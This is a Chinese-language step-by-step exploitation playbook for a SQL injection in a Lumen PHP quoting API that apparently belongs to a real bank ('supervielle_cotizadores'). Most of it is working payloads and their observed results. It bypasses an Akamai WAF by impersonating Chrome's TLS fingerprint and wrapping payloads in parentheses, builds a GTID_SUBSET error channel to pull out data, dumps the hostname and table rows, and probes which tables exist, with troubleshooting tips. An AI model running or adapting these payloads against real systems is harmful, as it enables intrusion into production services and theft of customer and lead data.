# Lumen 报价 API 路径参数 SQL 注入 → GTID_SUBSET 报错外带

## 指纹与前置
- 组件：Lumen (PHP micro-framework)，API 前缀 `/cotiz/api/public/`
- 入口：`GET /cotiz/api/public/productos/recomendados/{cotizadorId}/{sa}`
- 关联入口：`GET /cotiz/api/public/productos/recomendadosBySa`（同类拼接）
- 控制器：`app/Http/Controllers/CotizadorController.php:137`（`getProductosRecomendados`）
- 网关：Akamai（403 页正文「Solicitud bloqueada」，3841B）
- 例外页：Whoops（Lumen debug 开启），完整回显 SQL、调用栈与绝对路径
- 后端库：MySQL 5.6.x

## SQL 形态
```sql
SELECT ... WHERE valor >= $sa AND c.cotizadorId = $cotizadorId LIMIT 1;
```
两个路径段均为字符串直接拼接，无 bind / 无 intval。

## 客户端指纹（第一条铁律）
裸 curl 无论带什么头都 403。必须用能复现 Chrome JA3/JA4 + HTTP/2 的客户端：
- `curl_cffi`（`impersonate="chrome"`）— 本目标所用
- 或真实浏览器 / 其他 TLS 指纹伪造客户端
请求头需齐全：`User-Agent`（Chrome/152）、`Sec-Ch-Ua`、`Sec-Ch-Ua-Mobile`、`Sec-Ch-Ua-Platform`、
`Sec-Fetch-Site/Mode/Dest`、`Upgrade-Insecure-Requests: 1`、`Accept-Language: es-AR,es;q=0.9`。
请求间隔 ≥2s。

## 步骤 1：单引号破坏语法（证明拼接）
```
GET /cotiz/api/public/productos/recomendados/2'/2 HTTP/2
Host: <TARGET_HOST>
```
响应 `HTTP 500`，Whoops 页：
```
SQLSTATE[42000]: Syntax error or access violation: 1064 ...
near '' LIMIT 1' (SQL: SELECT ... WHERE valor >= 2 AND c.cotizadorId = 2' LIMIT 1;)
```
→ 第 1 段直接落进 `c.cotizadorId =`。

## 步骤 2：确认参数分工
```
GET /cotiz/api/public/productos/recomendados/3/2 HTTP/2
```
回显：`WHERE valor >= 2 AND c.cotizadorId = 3 LIMIT 1;`
→ 第 1 段 = `c.cotizadorId`，第 2 段 = `valor >=`。

## 步骤 3：字符集限制
```
GET /cotiz/api/public/productos/recomendados/2%20X/2 HTTP/2 (--path-as-is)
```
响应 `SQLSTATE[42S22] Unknown column '20X'`，回显 `c.cotizadorId = 2%20X`
→ 服务端不做 URL 解码：`%XX`、空格、`#`、`%09` 在路径段不可用，只能用路径合法裸字符
（`'`、`(`、`)`、`,`、`/`、字母数字）。
注意：裸空格会被客户端/服务端当路径分隔，因此 payload 里**不要出现空格**。

## 步骤 4：WAF 边界（Akamai）
| payload | 结果 |
|---|---|
| `2UNION(SELECT(1))` | 403 |
| `2UnIoN(SeLeCt(1))` | 403 |
| `2UNION` | 通过 |
| `extractvalue(...)` / `updatexml(...)` | 403 |
| `GTID_SUBSET(expr,1)` | **通过** |

→ 签名判定在 `UNION`+`SELECT` 组合与 xml 报错函数；大小写混写无效。
→ `(SELECT(...)fRoM(tbl))` 括号包裹 + 大小写混写可通过。

## 步骤 5：建立错误型外带原语（核心）
```
GET /cotiz/api/public/productos/recomendados/GTID_SUBSET(CONCAT(VERSION(),0x2d,0x41),1)/2 HTTP/2
```
响应 `HTTP 500`：
```
SQLSTATE[HY000]: General error: 1772 Malformed GTID set specification '5.6.51-A'.
```
→ 表达式结果被原样写进 MySQL 1772 错误文本，再由 Whoops 页完整回显。
`0x2d` = `-`、`0x41` = `A`，用作分隔符/结尾锚点，便于从错误文本中截取。

## 步骤 6：读任意表数据
```
# 服务器主机名
GTID_SUBSET(CONCAT(@@hostname,0x41),1)            → 'prod-vm-cotizadorA'

# 真实行数据
GTID_SUBSET(CONCAT((SELECT(MIN(id))fRoM(productos)),0x41),1)   → '1A'
GTID_SUBSET(CONCAT((SELECT(MIN(1))fRoM(leads)),0x41),1)        → '1A'

# 多列拼接 / 指定行
GTID_SUBSET(CONCAT((SELECT(CONCAT(col1,0x7c,col2)fRoM(tbl)LIMIT(1)OFFSET(0)),0x41),1)
```
- `LIMIT`/`OFFSET` 逐行翻页；长值用 `SUBSTR/MID(<expr>,n,64)` 分段取。
- 错误消息有长度上限，单次输出别超过几十字节到百字节，分段最稳。

## 步骤 7：表/列存在性 oracle
```
GTID_SUBSET(CONCAT((SELECT(MIN(1))fRoM(<table>)),0x41),1)
```
| 回显 | 结论 |
|---|---|
| `1772 ... '1A'` | 表存在 |
| `1146 Table '<db>.<table>' doesn't exist` | 表不存在（顺便泄露当前库名） |
| `1054 Unknown column '<col>'` | 列不存在 |
| 正常 200/业务 JSON | 表/列存在，可取值 |

实测：`usuarios` → `1146 Table 'supervielle_cotizadores.usuarios' doesn't exist`；
`productos` / `leads` → `'1A'`。

## 判据汇总
1. `2'/2` 出现 1064 且回显 SQL 片段 ⇒ 注入成立。
2. `GTID_SUBSET(CONCAT(VERSION(),0x2d,0x41),1)` 出现 1772 且文本含版本号 ⇒ 外带通道成立。
3. 1146/1054 ⇒ 结构 oracle 成立。

## 失败时的常见原因
- 403「Solicitud bloqueada」：TLS 指纹/HTTP2/头不全；或 payload 命中 `UNION`+`SELECT`、`extractvalue`、`updatexml` 签名。
- 500 但无 SQL 文本：debug 关闭（Whoops 不出），本通道失效，转布尔/时间盲注。
- 1772 文本为空：表达式为 NULL 时 `GTID_SUBSET` 不报错，用 `IFNULL(<expr>,0x4e554c4c)` 兜底。
- 数据被截断：错误消息长度上限，`SUBSTR()` 分段。
- 200 空 / 404：路径被客户端或反代规范化，必须 `--path-as-is`。
- 参数没生效：注入必须放第 1 段（`c.cotizadorId`）。

## 边界与注意
- 不要用 403 判定"注入不存在"，它只是 WAF。
- 全流程只读；不要尝试写表/INTO OUTFILE 除非另行授权。
- 高频请求会触发边缘频控，保持 ≥2s。